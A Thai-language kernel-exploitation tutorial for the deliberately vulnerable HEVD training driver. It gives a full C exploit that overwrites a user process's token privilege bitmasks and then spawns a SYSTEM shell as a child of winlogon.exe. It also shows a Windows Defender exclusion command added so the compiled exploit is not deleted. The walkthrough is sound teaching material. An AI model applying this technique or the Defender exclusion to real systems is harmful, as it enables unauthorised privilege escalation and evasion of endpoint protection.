---
title: "HEVD: Token Privileges"
order: 30
draft: true
description: ไม่ขโมย Token ของใคร แค่เขียน 16 byte ลง Token ของตัวเอง แล้วให้ user ธรรมดากลายเป็น SYSTEM
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-data-only/hevd-token-privileges/cover.png
downloads:
  - name: win-hevd-token-privileges.zip
    url: /downloads/pwnbook/windows/win-hevd-token-privileges.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ทุกบทที่ผ่านมาเราจบด้วยท่าเดียวกันหมดเลยครับ คือ **`Token Stealing`** เอา pointer `Token` ของ `System` มาใส่ใน `_EPROCESS` ของเรา

แต่ถ้าย้อนไปดูบท [Introduction to Windows Kernel Exploitation](/pwnbook/windows/kernel-fundamental/introduction-to-windows-kernel-exploitation/) `Token` ไม่ได้เก็บแค่ว่า "เราคือใคร" มันเก็บด้วยว่า "เรา **ทำอะไรได้บ้าง**" สิ่งนั้นเรียกว่า **`Privilege`** ครับ

> 🤔 "ถ้าไม่เปลี่ยนว่าเราเป็นใคร แต่แก้ว่าเราทำอะไรได้บ้างแทนล่ะ ?"

บทนี้เราจะใช้บัคตัวเดิมจากบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) แต่เปลี่ยนตอนจบ และ จะรันจาก **user ธรรมดาที่ไม่ใช่ Administrator** ด้วย เพื่อให้เห็นว่ามันคือการยกระดับสิทธิ์จริง ๆ

> [!NOTE]
> ผมสร้าง user ชื่อ `student` ไว้บน Lab ด้วยคำสั่ง `net user student <password> /add` ครับ user นี้อยู่ใน group `Users` เฉย ๆ

----
# Privilege คืออะไร

`Privilege` คือสิทธิ์พิเศษที่ **ไม่ได้ผูกกับ object ตัวไหน** ครับ ต่างจาก permission ของไฟล์ที่บอกว่า "ใครเปิดไฟล์นี้ได้" `Privilege` บอกว่า "Process นี้ทำเรื่องระดับระบบเรื่องนี้ได้ไหม" เช่น

| Privilege | ทำอะไรได้ |
|:---|:---|
| `SeShutdownPrivilege` | ปิดเครื่อง |
| `SeLoadDriverPrivilege` | โหลด `Driver` |
| `SeBackupPrivilege` | อ่านไฟล์ได้ทุกไฟล์โดยไม่สน permission |
| `SeDebugPrivilege` | เปิด Process ของใครก็ได้ รวมถึงของ `SYSTEM` |
| `SeTcbPrivilege` | ทำตัวเป็นส่วนหนึ่งของระบบปฏิบัติการ |

ลองดูของ `student` ครับ

```text title="cmd (student)"
C:\pwn\hevd> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

มีแค่ 2 ตัว และ เป็นตัวที่ทำอะไรไม่ได้เลยครับ 555

## อยู่ตรงไหนใน Token

```text title="WinDbg"
lkd> dt nt!_TOKEN Privileges
   +0x040 Privileges : _SEP_TOKEN_PRIVILEGES
lkd> dt nt!_SEP_TOKEN_PRIVILEGES
   +0x000 Present          : Uint8B
   +0x008 Enabled          : Uint8B
   +0x010 EnabledByDefault : Uint8B
```

เป็นตัวเลข 64 bit 3 ตัวเรียงกันครับ **1 bit แทน 1 privilege**

| field | offset ใน `_TOKEN` | ความหมาย |
|:---|:---|:---|
| `Present` | `+0x40` | `Token` นี้ **มี** privilege ตัวไหนบ้าง |
| `Enabled` | `+0x48` | ตัวไหนที่ **เปิดใช้อยู่** ตอนนี้ |
| `EnabledByDefault` | `+0x50` | ตัวไหนที่เปิดมาตั้งแต่แรก |

ของ `student` ค่า `Present` คือ `0x200800000` ลองแปลงเป็น bit ดู

| bit | ค่า | privilege |
|:---|:---|:---|
| 23 | `0x800000` | `SeChangeNotifyPrivilege` |
| 33 | `0x200000000` | `SeIncreaseWorkingSetPrivilege` |

ตรงกับที่ `whoami /priv` บอกเป๊ะ ส่วนของ `System` คือ `0x1ff2ffffbc` ซึ่งมี bit ที่ 20 (`SeDebugPrivilege`) และ อีกเกือบทุกตัว

# แผน

```memory
id: priv-bits
title: _TOKEN ของ Process เรา
caption: `Token` ของ `student` ก่อน exploit มี privilege แค่ 2 ตัว
[_TOKEN ของเรา]
Present | 0x200800000 | +0x40 : มี 2 ตัว
Enabled | 0x200800000 | +0x48 : เปิดอยู่ 2 ตัว
[_TOKEN ของ System]
System Present | 0x1ff2ffffbc | +0x40 : มีเกือบทุกตัว
--- `read64` ค่า `Present` ของ `System` มาเก็บไว้
System Present #gold
--- `write64` ครั้งที่ 1 : เขียนทับ `Present` ของเรา ตอนนี้มีทุก privilege แต่ยังไม่ได้เปิดใช้
Present = 0x1ff2ffffbc | +0x40 : มีทุกตัว #red
--- `write64` ครั้งที่ 2 : เขียนทับ `Enabled` ของเรา ทุกตัวเปิดใช้ทันที
Enabled = 0x1ff2ffffbc | +0x48 : เปิดทุกตัว #red
```

เทียบกับ `Token Stealing` ครับ

| | Token Stealing | Token Privileges |
|:---|:---|:---|
| แก้อะไร | pointer `Token` ใน `_EPROCESS` ของเรา | ตัวเลข 2 ตัวใน `_TOKEN` ของเรา |
| หลัง exploit เราคือ | `nt authority\system` ทันที | ยังเป็น `student` เหมือนเดิม แต่ทำได้ทุกอย่าง |
| ยุ่งกับ object ของคนอื่นไหม | ใช่ Process เรากับ `System` ชี้ `Token` ตัวเดียวกัน | ไม่เลย แก้แต่ของตัวเอง |
| ต้องทำต่อไหม | ไม่ต้อง | ต้องใช้ privilege ที่ได้มาไปเอา `SYSTEM` อีกที |

# ลองเขียนดู

เอา `read64` / `write64` จากบทที่แล้วมาใช้ได้เลยครับ ส่วนที่เพิ่มมีแค่นี้

```c
u64 system_token = read64(system_proc + OFF_TOKEN) & ~0xfULL;
u64 my_token     = read64(me + OFF_TOKEN) & ~0xfULL;

u64 all = read64(system_token + OFF_PRESENT);
write64(my_token + OFF_PRESENT, all);
write64(my_token + OFF_ENABLED, all);
```

`& ~0xf` คือการล้าง 4 bit ล่างทิ้งครับ เพราะ field `Token` ใน `_EPROCESS` เป็น `_EX_FAST_REF` ที่เอา 4 bit ล่างไปเก็บ reference count (บทก่อนเราไม่ต้องล้างเพราะ copy ไปทั้งก้อน แต่บทนี้เราต้องใช้มันเป็น address จริง ๆ)

รันจาก `student` แล้วสั่ง `whoami /priv` ต่อเลย

```text title="cmd (student)" {5-7,23}
C:\pwn\hevd> exploit.exe priv
[+] System _TOKEN   = ffffa008e246b5d0
[+] our _TOKEN      = ffffa008e7729060
[+] System Present  = 1ff2ffffbc
[+] our Present     = 200800000
[+] our Enabled     = 200800000
[+] privileges written

Privilege Name                            Description                               State
========================================= ========================================= =======
SeCreateTokenPrivilege                    Create a token object                     Enabled
SeAssignPrimaryTokenPrivilege             Replace a process level token             Enabled
SeLockMemoryPrivilege                     Lock pages in memory                      Enabled
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process        Enabled
SeTcbPrivilege                            Act as part of the operating system       Enabled
SeSecurityPrivilege                       Manage auditing and security log          Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects  Enabled
SeLoadDriverPrivilege                     Load and unload device drivers            Enabled
...
SeBackupPrivilege                         Back up files and directories             Enabled
SeRestorePrivilege                        Restore files and directories             Enabled
SeShutdownPrivilege                       Shut down the system                      Enabled
SeDebugPrivilege                          Debug programs                            Enabled
...
SeCreateSymbolicLinkPrivilege             Create symbolic links                     Enabled
```

จาก 2 ตัวกลายเป็น 31 ตัว ด้วยการเขียนแค่ 16 byte ครับ ^^ (ผมตัดบางบรรทัดออกให้สั้นลง)

# จาก Privilege ไปเป็น SYSTEM

ตอนนี้ `whoami` ยังตอบว่า `student` อยู่นะครับ เราต้องเอา privilege ไปใช้ต่อ ตัวที่ง่ายที่สุดคือ **`SeDebugPrivilege`** เพราะมันทำให้ `OpenProcess` ข้าม permission ของ Process ไปได้เลย

เป้าหมายของเราคือ `winlogon.exe` ครับ มันรันเป็น `SYSTEM` และ มีอยู่ในทุก session ที่มีคน login อยู่

## ความพยายามครั้งแรก

ผมลองท่าที่คิดออกเป็นอย่างแรกก่อน คือเปิด `winlogon.exe` แล้ว copy `Token` ของมันมาสร้าง Process ใหม่

```c
HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &token);
```

```text title="cmd (student)" {2}
[+] opened winlogon.exe (pid 552)
[-] token failed: 5
```

`OpenProcess` ผ่าน แต่ `OpenProcessToken` ตอบ `5` (`ERROR_ACCESS_DENIED`) ครับ

เพราะ `Token` เป็น object อีกตัวหนึ่งที่มี permission ของตัวเอง แยกจากของ Process และ `SeDebugPrivilege` ช่วยข้ามให้แค่ตอนเปิด **Process** กับ **Thread** เท่านั้น

## ให้ winlogon เป็นพ่อ

เพราะฉะนั้นแล้วเราเปลี่ยนไปใช้สิ่งที่ `SeDebugPrivilege` ให้เราได้แน่ ๆ ดีกว่า คือ handle ของ Process

Windows มี feature หนึ่งที่ให้เราบอกได้ว่า Process ใหม่ที่จะสร้าง **มีพ่อเป็นใคร** (ถ้าเรามี handle ของพ่อที่มีสิทธิ์ `PROCESS_CREATE_PROCESS`) และ Process ลูกจะ **ได้ `Token` มาจากพ่อ**

```flow title="ขั้นตอนหลังได้ privilege"
OpenProcess | winlogon.exe ด้วยสิทธิ์ `PROCESS_CREATE_PROCESS` | ผ่านเพราะ `SeDebugPrivilege`
UpdateProcThreadAttribute | `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` = handle ของ winlogon | บอกว่าพ่อคือใคร
+ CreateProcessW | cmd.exe | ลูกของ winlogon ได้ `Token` ของ `SYSTEM`
```

```c
HANDLE parent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pid);

InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
UpdateProcThreadAttribute(si.lpAttributeList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                          &parent, sizeof(parent), NULL, NULL);

CreateProcessW(NULL, cmd, NULL, NULL, FALSE,
               EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
               NULL, L"C:\\", &si.StartupInfo, &pi);
```

# Exploit

```c title="exploit.c" collapse={30-43} {75,76,83,94}
// exploit.c : HEVD Arbitrary Write -> Token Privileges (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>
#include <tlhelp32.h>

#define IOCTL_ARBITRARY_WRITE 0x22200B

#define OFF_PID     0x440               // _EPROCESS.UniqueProcessId
#define OFF_LINKS   0x448               // _EPROCESS.ActiveProcessLinks
#define OFF_TOKEN   0x4b8               // _EPROCESS.Token
#define OFF_PRESENT 0x40                // _TOKEN.Privileges.Present
#define OFF_ENABLED 0x48                // _TOKEN.Privileges.Enabled

typedef unsigned long long u64;
typedef struct { u64 *What; u64 *Where; } WRITE_WHAT_WHERE;

HANDLE hevd;

void www(u64 *what, u64 *where) {
    WRITE_WHAT_WHERE req = { what, where };
    DWORD ret;
    DeviceIoControl(hevd, IOCTL_ARBITRARY_WRITE, &req, sizeof(req), NULL, 0, &ret, NULL);
}
u64  read64(u64 addr)             { u64 value = 0; www((u64 *)addr, &value); return value; }
void write64(u64 addr, u64 value) { www(&value, (u64 *)addr); }

// หา PID ของ winlogon.exe ที่อยู่ session เดียวกับเรา (ถ้าไม่มี เอาตัวไหนก็ได้)
DWORD find_winlogon(void) {
    DWORD pid = 0, my_session = 0, session = 0;
    PROCESSENTRY32 pe = { sizeof(pe) };
    ProcessIdToSessionId(GetCurrentProcessId(), &my_session);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    for (BOOL ok = Process32First(snap, &pe); ok; ok = Process32Next(snap, &pe)) {
        if (_stricmp(pe.szExeFile, "winlogon.exe")) continue;
        ProcessIdToSessionId(pe.th32ProcessID, &session);
        if (!pid || session == my_session) pid = pe.th32ProcessID;
    }
    CloseHandle(snap);
    return pid;
}

int main(int argc, char **argv) {
    LPVOID drivers[1024];
    DWORD  needed;

    hevd = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                       GENERIC_READ | GENERIC_WRITE, 0, NULL,
                       OPEN_EXISTING, 0, NULL);
    if (hevd == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    u64 nt = (u64)drivers[0];
    HMODULE user_nt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    u64 system_proc = read64(nt + ((u64)GetProcAddress(user_nt, "PsInitialSystemProcess") - (u64)user_nt));

    // [1] หา _TOKEN ของ System และ ของเรา
    u64 me = system_proc;
    while (read64(me + OFF_PID) != GetCurrentProcessId())
        me = read64(me + OFF_LINKS) - OFF_LINKS;
    u64 system_token = read64(system_proc + OFF_TOKEN) & ~0xfULL;
    u64 my_token     = read64(me + OFF_TOKEN) & ~0xfULL;
    printf("[+] System _TOKEN   = %llx\n", system_token);
    printf("[+] our _TOKEN      = %llx\n", my_token);

    // [2] ดูว่า System มี privilege อะไรบ้าง
    u64 all = read64(system_token + OFF_PRESENT);
    printf("[+] System Present  = %llx\n", all);
    printf("[+] our Present     = %llx\n", read64(my_token + OFF_PRESENT));
    printf("[+] our Enabled     = %llx\n", read64(my_token + OFF_ENABLED));

    // [3] เขียน 2 ครั้ง : มีทุก privilege และ เปิดใช้ทุกตัว
    write64(my_token + OFF_PRESENT, all);
    write64(my_token + OFF_ENABLED, all);
    puts("[+] privileges written");

    if (argc > 1 && !strcmp(argv[1], "priv")) { system("whoami /priv"); return 0; }

    // [4] ใช้ SeDebugPrivilege เปิด Process ของ SYSTEM แล้วสร้าง Process ใหม่ให้เป็น "ลูก" ของมัน
    DWORD  pid = find_winlogon();
    HANDLE parent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pid);
    if (!parent) { printf("[-] OpenProcess failed: %lu\n", GetLastError()); return 1; }
    printf("[+] opened winlogon.exe (pid %lu)\n", pid);

    SIZE_T size = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &size);
    STARTUPINFOEXW si = { 0 };
    si.StartupInfo.cb = sizeof(si);
    si.StartupInfo.lpDesktop = L"winsta0\\default";          // ให้หน้าต่างโผล่บน desktop ของเรา
    si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(size);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
    UpdateProcThreadAttribute(si.lpAttributeList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                              &parent, sizeof(parent), NULL, NULL);

    PROCESS_INFORMATION pi;
    wchar_t cmd[260];
    mbstowcs(cmd, argc > 1 ? argv[1] : "cmd.exe", 260);
    if (!CreateProcessW(NULL, cmd, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                        NULL, L"C:\\", &si.StartupInfo, &pi)) {
        printf("[-] CreateProcess failed: %lu\n", GetLastError()); return 1;
    }
    printf("[+] child of winlogon started (pid %lu)\n", pi.dwProcessId);
    return 0;
}
```

```text title="Developer Command Prompt"
C:\pwn\hevd> cl exploit.c psapi.lib advapi32.lib
```

![system](/images/pwnbook/windows/kernel-data-only/hevd-token-privileges/priv-system.png "หน้าต่างบนคือ student หน้าต่างล่างคือ cmd ตัวใหม่ที่เป็นลูกของ winlogon")

หน้าต่างบนรันเป็น `student` (ดูที่ title bar) พอรัน exploit ก็มี `cmd` หน้าต่างใหม่โผล่ขึ้นมา และ `whoami` ในนั้นตอบว่า `nt authority\system` ครับ!

> [!WARNING] Windows Defender
> ตอนผม compile ไฟล์นี้ครั้งแรก `Windows Defender` ลบมันทิ้งทันทีครับ โดยบอกว่าเป็น `Trojan:Win32/Bearfoos.A!ml` (ทั้งที่บทก่อน ๆ ไม่เคยโดน) ผมเลยต้องเพิ่ม folder ของ Lab เข้า exclusion ด้วย `Add-MpPreference -ExclusionPath C:\pwn` การเปิด `winlogon.exe` แล้วสร้าง Process ลูกเป็นพฤติกรรมที่ antivirus จับตาอยู่ครับ

# แล้วควรใช้ท่าไหน

| | Token Stealing | Token Privileges |
|:---|:---|:---|
| จำนวน write | 1 ครั้ง (8 byte) | 2 ครั้ง (16 byte) |
| ต้อง leak อะไร | `_EPROCESS` ของเรา และ ของ `System` | เหมือนกัน (เพื่อหา `_TOKEN`) |
| ได้ `SYSTEM` ทันทีไหม | ได้ | ต้องเขียนโค้ดฝั่ง User ต่อ |
| ถ้าเขียนได้แค่บาง bit | ใช้ไม่ได้ ต้องเขียน pointer ทั้งตัว | **ใช้ได้** แค่เปิด bit 20 ใน `Present` และ `Enabled` ก็ได้ `SeDebugPrivilege` แล้ว |

แถวสุดท้ายคือเหตุผลที่ท่านี้มีค่าครับ บัคจริงหลายตัวไม่ได้ใจดีแบบ `HEVD` ที่ให้เขียน 8 byte อะไรก็ได้ บางตัวเขียนได้แค่ค่าคงที่ บางตัวแค่ `+1` หรือ `OR` bit เดียว กับ `Token Stealing` บัคแบบนั้นใช้ไม่ได้ แต่กับ `Privileges` แค่นั้นก็พอ

> [!NOTE]
> บรรทัด "เปิดแค่ bit 20" ในบทนี้ไม่ได้ลองนะครับ exploit ตรงนี้เขียนทับทั้ง 2 field ด้วยค่าของ `System` ไปเลย แต่เราจะลองจริงในบท [Kernel Address Leaks](/pwnbook/windows/kernel-data-only/kernel-address-leaks/) ซึ่งใช้ได้

# วิธีแก้

บัคยังเป็นตัวเดิมจากบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) ครับ วิธีแก้ก็เหมือนเดิม คือ `ProbeForRead` / `ProbeForWrite` กับ pointer ที่มาจาก User ทุกตัว

ส่วนฝั่ง Windows เอง ไม่มี mitigation ตัวไหนใน [Windows Kernel Mitigations](/pwnbook/windows/kernel-fundamental/windows-kernel-mitigations/) ที่ห้ามการแก้ `Privileges` ตรง ๆ ครับ เพราะมันเป็นข้อมูลธรรมดาที่ `Kernel` เองก็ต้องแก้ได้

# สรุป

- `Privilege` เก็บเป็น bitmask ใน `_TOKEN` ที่ offset `0x40` (`Present`) และ `0x48` (`Enabled`)
- เขียนทับ 2 ค่านี้ด้วยค่าของ `System` แล้ว Process เราจะมีทุก privilege โดยที่ยังเป็น user เดิม
- `SeDebugPrivilege` ทำให้เปิด Process ของ `SYSTEM` ได้ แต่ **ไม่ได้** ทำให้เปิด `Token` ของมันได้
- สร้าง Process ใหม่โดยให้ `winlogon.exe` เป็นพ่อ แล้วลูกจะได้ `Token` ของ `SYSTEM` มาเอง
- ทั้งหมดนี้ไม่มี shellcode ไม่มี `ROP` และ ไม่ได้แตะ `CR4` เลย

ประมาณนี้ครับ!
